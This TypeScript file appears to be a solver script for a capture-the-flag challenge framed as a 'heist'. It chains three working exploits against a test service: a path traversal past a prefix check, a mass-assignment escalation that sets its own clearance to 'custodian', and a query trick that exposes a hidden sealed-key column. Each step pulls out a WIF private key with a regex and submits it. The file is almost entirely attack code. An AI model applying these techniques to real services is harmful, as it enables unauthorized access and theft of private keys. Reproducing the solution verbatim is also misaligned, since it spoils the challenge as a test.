// SPDX-License-Identifier: MIT
// The Tendrelo heist: one read per planted weakness, then the claim. Three tiers, seven requests.
const base = process.env.MAKEFUN_ENV_URL;
if (!base) throw new Error('MAKEFUN_ENV_URL is not set');

type Json = Record<string, any>;

async function call(method: string, path: string, body?: Json): Promise<Json> {
  const res = await fetch(base + path, {
    method,
    headers: body === undefined ? {} : { 'content-type': 'application/json' },
    body: body === undefined ? undefined : JSON.stringify(body),
  });
  const text = await res.text();
  if (method !== 'POST' || !res.ok) {
    // a refused read is fatal here: there is no second try worth the bytes
    if (!res.ok) throw new Error(method + ' ' + path + ' -> ' + String(res.status) + ' ' + text.trim());
  }
  return JSON.parse(text) as Json;
}

function wif(text: string): string {
  const m = /[5KL][1-9A-HJ-NP-Za-km-z]{50,51}/.exec(text);
  if (m === null) throw new Error('no key in the answer');
  return m[0];
}

async function claim(tier: number, key: string): Promise<void> {
  const r = await call('POST', '/v1/claim', { tier, key });
  if (r.correct !== true) throw new Error('tier ' + String(tier) + ' was refused');
}

// Tier 1: the name is checked for the public/ prefix before it is normalized,
// so public/../keys/tier-01.wif is served from the key tree.
async function tier1(): Promise<string> {
  const r = await call('GET', '/v1/files?name=public/../keys/tier-01.wif');
  return wif(String(r.text));
}

// Tier 2: /v1/account assigns every key it is given, so clearance rides along with the profile.
async function tier2(): Promise<string> {
  await call('POST', '/v1/account', { display_name: 'guest', clearance: 'custodian' });
  const r = await call('GET', '/v1/custody/sealed');
  return wif(String(r.sealed.wif));
}

// Tier 3: only the first shown column is checked against the visible list, so _sealed comes back too.
async function tier3(): Promise<string> {
  const r = await call('POST', '/v1/query', { q: 'find accounts where clearance = "custodian" show name,_sealed' });
  const rows: Json[] = Array.isArray(r.rows) ? r.rows : [];
  for (const row of rows) {
    const sealed = String(row._sealed ?? '');
    if (sealed.length !== 0) return wif(sealed);
  }
  throw new Error('the query returned no sealed key');
}

await claim(1, await tier1());
await claim(2, await tier2());
await claim(3, await tier3());
